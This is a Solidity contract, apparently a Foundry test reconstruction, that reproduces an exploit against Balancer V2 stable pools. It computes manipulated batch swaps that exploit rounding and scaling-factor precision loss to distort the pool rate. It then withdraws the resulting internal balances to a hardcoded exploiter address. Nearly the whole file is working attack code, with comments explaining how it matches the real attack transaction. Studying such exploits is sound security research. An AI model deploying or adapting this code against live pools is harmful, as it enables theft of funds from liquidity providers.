// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import { Test, console } from "forge-std/Test.sol";
import { IAsset } from "@balancer-labs/v2-interfaces/contracts/vault/IAsset.sol";
import "@balancer-labs/v2-interfaces/contracts/vault/IVault.sol";
import "@balancer-labs/v2-solidity-utils/contracts/helpers/ScalingHelpers.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/FixedPoint.sol";
import "@balancer-labs/pool-stable/contracts/StableMath.sol";
import "@balancer-labs/v2-interfaces/contracts/solidity-utils/helpers/BalancerErrors.sol";
import "@balancer-labs/v2-interfaces/contracts/standalone-utils/IProtocolFeePercentagesProvider.sol";
import "@balancer-labs/v2-pool-utils/contracts/external-fees/ExternalFees.sol";
import { BalancerAttackerTwo } from "./BalancerAttackerTwo.sol";

interface IBalancerPool {
    function getScalingFactors() external view returns (uint256[] memory);
    function updateTokenRateCache(IERC20 token) external;
    function getAmplificationParameter() external view returns (uint256, bool, uint256);
    function totalSupply() external view returns (uint256);
    function getActualSupply() external view returns (uint256);
    function getPoolId() external view returns (bytes32);
    function getBptIndex() external view returns (uint256);
    function getRateProviders() external view returns (address[] memory);
    function getSwapFeePercentage() external view returns (uint256);
    function getRate() external view returns (uint256);
    function getLastJoinExitData() external view returns (uint256, uint256);
    function getProtocolFeePercentageCache(uint256 feeType) external view returns (uint256);
}

interface IERC20Meta is IERC20 {
    function decimals() external view returns (uint8);
}

struct SwapContext {
    uint256[] balances;
    IERC20[] tokens;
    uint256[] sF;
    uint256 numSwaps;
    uint256 targetBalance;
    uint256 trickIndex;
    uint256 nonTrickIndex;
    uint256 bptIndex;
    uint256 trickAmt;
    uint256 currentAmp;
    uint256 swapFeePercent;
    bytes32 poolId;
}

//forge test --match-path test/Balancer/BalancerHack.t.sol -vvvv > forge_output.log 2>&1
contract BalancerAttack {
    using FixedPoint for uint256;
    
    address constant RECIPIENT = 0xAa760D53541d8390074c61DEFeaba314675b8e3f; //Balancer Exploiter 2
    address constant BALANCER_V2 = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    //stack too deep issues so added these global vars
    uint256 actualSupply; 
    address pool;
    address[]  rateProviders;
    int256[] balanceDeltas;

    constructor(
        address pool1,
        uint256 targetBalance1,
        uint256 numSwaps1,
        address pool2,
        uint256 targetBalance2,
        uint256 numSwaps2
    ) {
        BalancerAttackerTwo balancerHelper = new BalancerAttackerTwo();

        balanceDeltas = new int256[](3);

        if (pool1 != address(0)) {
            pool = pool1; // stack too deep issues otherwise. I know it seems redundant
            start(targetBalance1, numSwaps1, balancerHelper);

        }
        if (pool2 != address(0)) {
            pool = pool2; // stack too deep issues otherwise
            start(targetBalance2, numSwaps2, balancerHelper);
        }
        
        console.log('Deployed attacker contract at:', address(this));
    }

    function start(uint256 targetBalance, uint256 numSwaps, BalancerAttackerTwo balancerHelper) internal {
        console.log('Start.');

        bytes32 poolId = IBalancerPool(pool).getPoolId();
        uint256 bptIndex = IBalancerPool(pool).getBptIndex(); 
        (IERC20[] memory tokens, uint256[] memory startingBalances, uint256 lastChangeBlock) = IVault(BALANCER_V2).getPoolTokens(poolId);
        IAsset[] memory assets = new IAsset[](tokens.length);
        for (uint i = 0; i < tokens.length; i++) {
            console.log(address(tokens[i]));
            tokens[i].approve(BALANCER_V2, type(uint256).max);
            assets[i] = IAsset(address(tokens[i]));
            console.log('startingBalances[i]:', startingBalances[i]);
        }

        uint256[] memory sF = IBalancerPool(pool).getScalingFactors();
        for (uint i =0; i< sF.length; i++) {
            console.log('sF:', sF[i]);
        }

        rateProviders = IBalancerPool(pool).getRateProviders();

        for (uint i =0; i< rateProviders.length; i++) {
            if (rateProviders[i] != address(0)) {
                IBalancerPool(pool).updateTokenRateCache(tokens[i]); 
            }
        }

        uint256[] memory sF_after = IBalancerPool(pool).getScalingFactors();

        uint256 trickIndex; 
        uint256 trickRate;

        // the Trickindex is the largest scaling factor (most manipulated token)
        for (uint i =0; i< sF.length; i++) { 
            if (sF[i] > trickRate) { 
                trickIndex = i;         
                trickRate = sF[i];      
            }
        }
        console.log('TrickIndex:', trickIndex);
        console.log('TrickRate:', trickRate);  // Although they log this rate, the rate we use in the calculation is the "sF_after"

        (uint256 currentAmp,,) = IBalancerPool(pool).getAmplificationParameter();

        uint256 nonTrickIndex;
        uint256 nonTrickRate = type(uint256).max; // not needed for actual attack but for determing nonTrickIndex below

        // the nonTrickindex is the lowest scaling factor
        for (uint i =0; i< tokens.length; i++) {
            if (i == bptIndex || i == trickIndex) continue;
            if (sF[i] < nonTrickRate) {
                nonTrickRate = sF[i];
                nonTrickIndex = i;
            }
        }

        console.log('NonTrickIndex:', nonTrickIndex); // not sure if theres a reason why getAmp is called in between the trickIndex and nonTrickIndex. Am I missing something here?
        console.log('currentAmp:', currentAmp);

        uint256 swapFeePercent = IBalancerPool(pool).getSwapFeePercentage();

        uint256 rate = IBalancerPool(pool).getRate();

        (,uint256[] memory balances,) = IVault(BALANCER_V2).getPoolTokens(poolId); // I think this was called a second time to assign a new balances array that will end up getting mutated, and keep the starting Balances array to log for comparison later
        
        actualSupply = IBalancerPool(pool).getActualSupply();

        uint256 tS = _upscale(actualSupply, 1003e15); //Refer to explenation in the readMe but I'm fairly sure this is correct (x1.003)
        console.log('tS:', tS);

        uint256 trickAmt = 1e18 / (trickRate - 1e18); // Honestly I got this from a seperate analysis article. I guess the 1e18 is actually the sF so we're converting to the token difference so like x(rateX) = y(rateY), and since rateY =1 and y is also 1, the delta is rateX -1 so x = 1/(rateX-1) (1 as in 1e18)
        console.log('trickAmt:', trickAmt);

        console.log('Here: ', address(this));
        

        SwapContext memory sC = SwapContext({ // This struct is to avoid stack too deep errors
            balances: balances,
            tokens: tokens,
            sF: sF_after,
            numSwaps: numSwaps, // not needed for Round1 but needed for Round2
            targetBalance: targetBalance,
            trickIndex: trickIndex,
            nonTrickIndex: nonTrickIndex,
            bptIndex: bptIndex,
            trickAmt: trickAmt,
            currentAmp: currentAmp,
            swapFeePercent: swapFeePercent,
            poolId: poolId
        });
    

        doBatch(startingBalances, sC, assets, tS, balancerHelper);        

        end(sC, rate);
        
    }

    function end(SwapContext memory sC, uint256 rate) internal {

        (,uint256[] memory finalBalances,) = IVault(BALANCER_V2).getPoolTokens(sC.poolId);
        for (uint i =0; i< finalBalances.length; i++) {
            console.log("end__balances[i] ", finalBalances[i]);
        }
        console.log('poolRate0:', rate);
        rate = IBalancerPool(pool).getRate();
        console.log('poolRate1:', rate);        
    }

    function doBatch(
        uint256[] memory balances,
        SwapContext memory sC,
        IAsset[] memory assets,
        uint256 tS,
        BalancerAttackerTwo balancerHelper
    ) internal {

        IVault.BatchSwapStep[] memory amts1 = generateAmts1(sC);

        console.log('Done with amts1');

        IVault.BatchSwapStep[] memory amts2 = generateAmts2(sC, balancerHelper);

        IVault.BatchSwapStep[] memory amts3 = generateAmts3(sC, tS);

        console.log('Doing Batch');

        uint256 finalSize = amts1.length + amts2.length + amts3.length;
        IVault.BatchSwapStep[] memory allSwaps = new IVault.BatchSwapStep[](finalSize);
        uint256 k = 0;
        for (uint i = 0; i < amts1.length; i++) {
            allSwaps[k++] = amts1[i];
        }
        for (uint i = 0; i < amts2.length; i++) {
            allSwaps[k++] = amts2[i];
        }
        for (uint i = 0; i < amts3.length; i++) {
            allSwaps[k++] = amts3[i];
        }

        IVault.FundManagement memory funds = IVault.FundManagement({
            sender: address(this),
            fromInternalBalance: true,
            recipient: payable(address(this)),
            toInternalBalance: true
        });

        int256[] memory limits = new int256[](sC.balances.length);
        for (uint i =0; i< limits.length; i++) {
            limits[i] = int256(type(uint256).max); // max limit
        }

        uint256 deadline = block.timestamp + 20;

        int256[] memory results = IVault(BALANCER_V2).batchSwap(
            IVault.SwapKind.GIVEN_OUT,
            allSwaps,
            assets,
            funds,
            limits,
            deadline
        );
        
        for (uint i =0; i< results.length; i++) {
            console.log('startBalancesi', balances[i]);
            console.log('Asset Deltasi:', results[i]);
        }

        console.log('Ending invariant');
    }

    function generateAmts1(SwapContext memory sC) internal returns(IVault.BatchSwapStep[] memory) {
        uint256 guessLength = 150; // arbitrary length as we determine actual length after we reach target balances
        IVault.BatchSwapStep[] memory swapsRound1 = new IVault.BatchSwapStep[](guessLength);

        /**
         * @dev this feepercentageCache is the biggest liberty I've taken compared to the real Tx as they do not call this.
         * I'm assuming they hardcode it with the 5e17 and/or target pools with that value, (or most/all V2 pools just use this same val).
         * I'm not sure how else they would know to stop at the target balances without simulating the swap as I have done here.
         * Early on I was approximating by just using the amountOut as the bptIn directly but that led to small errors that compounded,
         * so I think this is the most accurate way to do it.
         */
        uint256 protocolFeePercentageCache = IBalancerPool(pool).getProtocolFeePercentageCache(ProtocolFeeType.SWAP); // 2 for swap fees
        
        uint256 amountOut;    
        uint i; // Functions as a counter to determine number of swaps

        //The while loop condition(s) feels kind of sketchy but it works so...
        while (sC.balances[sC.nonTrickIndex] != sC.targetBalance && sC.balances[sC.trickIndex] != sC.targetBalance) {

            for (uint indexOut =0; indexOut<sC.balances.length; indexOut++) {
                if (indexOut == sC.bptIndex) {
                    continue;
                }

                amountOut = _upscale(sC.balances[indexOut]-sC.targetBalance, 99e16);

                if (amountOut < 100 ) {
                    amountOut+=1; // I might just be cheating here but hey it isn't stupid if it works.
                }

                swapsRound1[i] = IVault.BatchSwapStep({
                    poolId: sC.poolId,
                    assetInIndex: sC.bptIndex,
                    assetOutIndex: indexOut,
                    amount: amountOut,
                    userData: ""
                }); 

                uint256 bptamountIn = _swapWithBPTforTokenOut(sC, sC.bptIndex, indexOut, amountOut, protocolFeePercentageCache);
                sC.balances[sC.bptIndex] += bptamountIn;
                sC.balances[indexOut] -= amountOut;
                i++;
            }         
           
        }
        
        //Not really sure a way around this
        IVault.BatchSwapStep[] memory swapsTrimmed = new IVault.BatchSwapStep[]((i));
        for (uint j =0; j < i; j++) {
            swapsTrimmed[j] = swapsRound1[j];
        }
        
        return swapsTrimmed;

    }

    /**
     * @dev Modified Balancer function to simulate swap of BPT for token Out. We are ignoring the 'preJoinExit' fees
     * but that is quite complicated and not very feasible since that logic requires reading various storage variables inside the pool.
     * It often resolves to 0 anyway and I'm almost certain the real attack didn't incorporate it either.
     */
    function _swapWithBPTforTokenOut(
        SwapContext memory sC,
        uint256 indexIn,
        uint256 indexOut,
        uint256 amountOut,
        uint256 protocolFeePercentageCache
    ) internal returns (uint256) {

        uint256[] memory registeredBalances = copyUintArray(sC.balances); // To avoid mutating the balances. I could just scale them back down after but don't want to deal with potential rounding errors
        

        _upscaleArray(registeredBalances, sC.sF);
        
        uint256 amount = _upscale(amountOut, sC.sF[indexOut]);

        uint256[] memory balances = _dropBptItem(registeredBalances, sC.bptIndex);

        uint256 invariant = StableMath._calculateInvariant(
            sC.currentAmp,
            balances
        );

        uint256[] memory amountsOut = new uint256[](balances.length);
        indexOut = _skipBptIndex(indexOut, sC.bptIndex);
        amountsOut[indexOut] = amount;

        uint256 bptamountIn = StableMath._calcBptInGivenExactTokensOut(
            sC.currentAmp,
            balances,
            amountsOut,
            actualSupply,
            invariant,
            sC.swapFeePercent
        );
        
        balances[indexOut] = balances[indexOut] - amount;
        
        uint256 postJoinExitSupply = actualSupply - bptamountIn;

        _updateInvariantAfterJoinExit(sC.currentAmp, balances, invariant, postJoinExitSupply, protocolFeePercentageCache);

        return _downscaleUp(bptamountIn, sC.sF[sC.bptIndex]); // bpt wouldnt really ever be scaled /have a scaling factor but this matches the logic anyway
        
    }

    function _updateInvariantAfterJoinExit(
        uint256 currentAmp,
        uint256[] memory balances,
        uint256 preJoinExitInvariant,
        uint256 postJoinExitSupply,
        uint256 protocolFeePercentageCache
    ) internal returns (uint256) {
        uint256 preJoinExitSupply = actualSupply;
        uint256 postJoinExitInvariant = StableMath._calculateInvariant(currentAmp, balances);

        uint256 supplyGrowthRatio = postJoinExitSupply.divDown(preJoinExitSupply);
        uint256 feelessInvariant = preJoinExitInvariant.mulDown(supplyGrowthRatio);
    

        if (postJoinExitInvariant > feelessInvariant) { //"If" condition will pretty much always be true for what we're doing but keeping this to maintain same logic
            uint256 invariantDeltaFromFees = postJoinExitInvariant - feelessInvariant;
            uint256 protocolOwnershipPercentage = Math.divDown(
                Math.mul(invariantDeltaFromFees, protocolFeePercentageCache),
                postJoinExitInvariant
            );

            if (protocolOwnershipPercentage > 0) {
                uint256 protocolFeeAmount = ExternalFees.bptForPoolOwnershipPercentage(
                    postJoinExitSupply,
                    protocolOwnershipPercentage
                );
                actualSupply = postJoinExitSupply + protocolFeeAmount;
            }
        }

        return postJoinExitInvariant;
    }

    //Helper function to avoid mutating original array
    function copyUintArray(uint256[] memory arr) internal pure returns (uint256[] memory) {
        uint256[] memory copy = new uint256[](arr.length);
        for (uint256 i = 0; i < arr.length; i++) {
            copy[i] = arr[i];
        }
        return copy;
    }

    //Balancer function modified to pass variable rather than read from storage
    function _skipBptIndex(uint256 index, uint256 bptIndex) internal view returns (uint256) {
        _require(index != bptIndex, Errors.OUT_OF_BOUNDS);
        return index < bptIndex ? index : index.sub(1);
    }

    //Balancer function modified to pass variable rather than read from storage
    function _dropBptItem(uint256[] memory amounts, uint256 bptIndex) internal view returns (uint256[] memory) {
        uint256[] memory amountsWithoutBpt = new uint256[](amounts.length - 1);
        for (uint256 i = 0; i < amountsWithoutBpt.length; i++) {
            amountsWithoutBpt[i] = amounts[i < bptIndex ? i : i + 1];
        }

        return amountsWithoutBpt;
    }

    //We want the Round2 swaps to go in the direction from the lower sF -> higher sF
    function _determineSFSwapDirection(uint256[] memory sF) internal returns (uint256 indexIn, uint256 indexOut) {
        uint256 lowestSF = type(uint256).max;
        uint256 highestSF = 0;
        for (uint i =0; i< sF.length; i++) {
            if (sF[i] < lowestSF) {
                lowestSF = sF[i];
                indexIn = i;
            }
            if (sF[i] > highestSF) {
                highestSF = sF[i];
                indexOut = i;
            }
        }
    }

    function generateAmts2(SwapContext memory sC, BalancerAttackerTwo balancerHelper) internal returns (IVault.BatchSwapStep[] memory) {

        uint256[] memory swapAmounts = _calculateSwaps(sC, balancerHelper);

        uint256 length = swapAmounts.length;

        IVault.BatchSwapStep[] memory swapsRound2 = new IVault.BatchSwapStep[](length);

        bool backwards;

        for (uint i =0; i < length; i++) {
            if (backwards) {
                    swapsRound2[i] = IVault.BatchSwapStep({
                        poolId: sC.poolId,
                        assetInIndex: sC.trickIndex,
                        assetOutIndex: sC.nonTrickIndex,
                        amount: swapAmounts[i],
                        userData: ""
                    });
            } else {
                swapsRound2[i] = IVault.BatchSwapStep({
                    poolId: sC.poolId,
                    assetInIndex: sC.nonTrickIndex,
                    assetOutIndex: sC.trickIndex,
                    amount: swapAmounts[i],
                    userData: ""
                });
            }

            /**
             * This logic checks the previous swap to determine direction, which may not handle the very first swap properly.
             * Though I think this edge case is unlikely and maybe not even possible, since the tokens start with the same balance (targetBal), 
             * so there should always be enough of a balance so that we shouldnt ever need to go 'backwards' for the first swap.
             */ 
            if (swapAmounts[i] == sC.trickAmt) {
                backwards = true;
            } else {
                backwards = false;
            }
        }
        
        return swapsRound2;        
      
    }

    /** 
     * @dev  Stack too deep so implementing this as a separate function.
     */
    function _calculateSwaps (
        SwapContext memory sC,
        BalancerAttackerTwo balancerHelper
        ) internal returns (uint256[] memory) {

        uint256[] memory newBalances = new uint256[](sC.balances.length -1); // dropping bpt index
        uint256[] memory sF_new = new uint256[](sC.sF.length -1); // same as balances length
        uint256 j;
        for (uint256 i =0; i< sC.balances.length; i++) {
            if (i == sC.bptIndex) {
                continue;
            }
            newBalances[j] = sC.balances[i];
            sF_new[j] = sC.sF[i];
            j++;
        }
        (uint256 indexIn, uint256 indexOut) = _determineSFSwapDirection(sF_new);

        uint256[] memory swapAmounts = new uint256[](150); // arbitrary length
        
        uint256 counter;
        uint256 i = 0;

        /** "numSwaps" is a little misleading here. It's not total swaps but sort of total "rounds" 
         * (each time balance goes to 1 and we swap "backwards" to continue swapping and incurring 
         * precision loss)
         */
        while (counter < sC.numSwaps) {
            uint256 amountOut;
            uint256 round;

            (newBalances, amountOut, round) = _calculateSwap(
                newBalances,
                sF_new,
                indexIn,
                indexOut,
                sC.trickAmt,
                sC.currentAmp,
                sC.swapFeePercent,
                balancerHelper,
                counter
            );
            swapAmounts[i] = amountOut;
            counter = round;
            i++;         
        }

        uint256 newIdx;
        for (uint j =0; j< newBalances.length; j++) {
            if (newIdx == sC.bptIndex) {
                newIdx++;
            }
            sC.balances[newIdx] = newBalances[j];
            newIdx++;
        }

        uint256[] memory finalSwapAmounts = new uint256[](i);
        for (uint j =0; j< i; j++) {
            finalSwapAmounts[j] = swapAmounts[j];
        }
        
    
        return finalSwapAmounts;

    }

    function _calculateSwap(
    uint256[] memory balances,
    uint256[] memory sF_new,
    uint256 indexIn,
    uint256 indexOut,
    uint256 trickAmt,
    uint256 currentAmp,
    uint256 swapFeePercent,
    BalancerAttackerTwo balancerHelper,
    uint256 counter
    ) internal returns (uint256[] memory, uint256, uint256) {
        uint256 checkBal = balances[indexOut];
        uint256 amountOut;
        uint256 tokenInIndex;
        uint256 tokenOutIndex;

        if (checkBal > trickAmt) {
            if (checkBal > trickAmt + 1) {
                amountOut = checkBal - trickAmt - 1;
            } else {
                amountOut = trickAmt;
            }
            tokenInIndex = indexIn;
            tokenOutIndex = indexOut;
        } else {
            if (checkBal == 1) {
                tokenInIndex = indexOut;
                tokenOutIndex = indexIn;
                amountOut = _truncateTo2SigDigits(balances[indexIn]);
                counter++;
            } else {
                console.log('-- I SCREWED UP --- (_calculateSwap)');
                revert();
            }
        }

        /** Try-catch to handle potential swap failures due to precision issues
         * I don't think it's a loop I think it's just hardcoded 3 tries as show.
         */ 
        try balancerHelper.swapGivenOut(
            balances,
            sF_new,
            tokenInIndex,
            tokenOutIndex,
            amountOut,
            currentAmp,
            swapFeePercent
        ) returns (uint256[] memory result) {
            return (result, amountOut, counter);
        } catch {
            amountOut = amountOut * 90 / 100;
            try balancerHelper.swapGivenOut(
                balances,
                sF_new,
                tokenInIndex,
                tokenOutIndex,
                amountOut,
                currentAmp,
                swapFeePercent
            ) returns (uint256[] memory result) {
                return (result, amountOut, counter);
            } catch {
                amountOut = amountOut * 90 / 100;
                try balancerHelper.swapGivenOut(
                    balances,
                    sF_new,
                    tokenInIndex,
                    tokenOutIndex,
                    amountOut,
                    currentAmp,
                    swapFeePercent
                ) returns (uint256[] memory result) {
                    return (result, amountOut, counter);
                } catch {
                    console.log('-- I SCREWED UP --- (_calculateSwap, after retries)');
                    revert(); // This shouldn't ever trigger
                }
            }
        }
    }

    //This might be me overcomplicating things but with the change in sig figs as the balance gets lower i think there may have been a helper function like this.
    function _truncateTo2SigDigits(uint256 value) internal pure returns (uint256) {
        if (value < 100) return value; // Already 2 digits or less

        uint256 digits = 0;
        uint256 temp = value;
        while (temp >= 100) { // counts to 2 sig figs (i.e. 99 or less)
            temp /= 10;
            digits++;
        }

        uint256 factor = 10 ** digits;
        return (value / factor) * factor; // Truncate to 2 sig figs
    }

    function generateAmts3(SwapContext memory sC, uint256 tS) internal returns(IVault.BatchSwapStep[] memory) {
        (uint256[] memory incAmts, uint256 length) = generateIncrementalSwaps(tS);

        IVault.BatchSwapStep[] memory swapsRound3 = new IVault.BatchSwapStep[](length + sC.sF.length - 1);        

        uint256[] memory tokenIndices = new uint256[](sC.sF.length -1);
        uint idx;
        for (uint i =0; i<sC.sF.length; i++) {
            if (i == sC.bptIndex) continue; // skip over bpt
            tokenIndices[idx++] = i;
        }

        //Loop through incAmts and tokenIndices to create swaps
        for (uint256 idx = 0; idx < length; idx++) {
            uint256 tokenIdx = idx % tokenIndices.length;
            swapsRound3[idx] = IVault.BatchSwapStep({
                poolId: sC.poolId,
                assetInIndex: tokenIndices[tokenIdx],
                assetOutIndex: sC.bptIndex,
                amount: incAmts[idx],
                userData: ""
            });
        }
        
        // uint256 finalAmtOut = Math.divUp(tS - incAmts[length - 1], sC.balances.length -1); // distribute final amountOut evenly among all non-BPT tokens
        //I thought it was divUp, but the third test case calculation results in exactly "...745" while the actual tx shows "...746". I'm assuming they instead kind of 'force' this round-up, even if the division lands exactly on an integer.
        uint256 finalAmtOut = Math.divDown(tS - incAmts[length - 1], sC.balances.length -1) + 1;

        //Final set of swaps to buy back BPT to ensure internal balance is >0
        for (uint256 idx = length; idx < length + tokenIndices.length; idx++) {
            uint256 tokenIdx = idx % tokenIndices.length;
            swapsRound3[idx] = IVault.BatchSwapStep({
                poolId: sC.poolId,
                assetInIndex: tokenIndices[tokenIdx],
                assetOutIndex: sC.bptIndex,
                amount: finalAmtOut,
                userData: ""
            });
        }
        
        return swapsRound3;
        
    }

    function generateIncrementalSwaps(uint256 tS) internal pure returns(uint256[] memory, uint256) {
        uint256 maxLength = 150; 
        uint256[] memory tempAmts = new uint256[](maxLength);
        uint256 counter =0;
        uint256 amount = 1e4;

        while (amount < tS) {
            tempAmts[counter] = amount;
            counter +=1;
            amount *= 1e3;
        }

        uint256[] memory result = new uint256[](counter);

        for (uint i =0; i< counter; i++) {
            result[i] = tempAmts[i];
        }

        return (result, counter);
    }

    // Unfortunately couldn't get the exact function name for this signature: 0x8a4f75d6 (though the input types are correct)
    function withdrawBalances(address[] memory pools) external {
       for (uint j=0; j< pools.length; j++) {
            console.log("j ", j);
            console.log('Pool ', pools[j]);

            bytes32 poolId = IBalancerPool(pools[j]).getPoolId();
            (IERC20[] memory tokens, , ) = IVault(BALANCER_V2).getPoolTokens(poolId);

            uint256[] memory internalBalances = IVault(BALANCER_V2).getInternalBalance(address(this), tokens);

            IVault.UserBalanceOp[] memory ops = new IVault.UserBalanceOp[](tokens.length);
            for (uint i =0; i< tokens.length; i++) {
                ops[i] = IVault.UserBalanceOp({
                    kind: IVault.UserBalanceOpKind.WITHDRAW_INTERNAL,
                    asset: IAsset(address(tokens[i])),
                    amount: internalBalances[i],
                    sender: address(this),
                    recipient: payable(RECIPIENT)
                });
            }
            IVault(BALANCER_V2).manageUserBalance(ops);
            for (uint i =0; i< tokens.length; i++) {
                console.log("mytoken i ", address(tokens[i]));
                console.log("mybal i ", tokens[i].balanceOf(RECIPIENT) / 1e18); // No external call to decimals() so I'm assuming 1e18 is hardcoded.
            }
        }
    }


    
}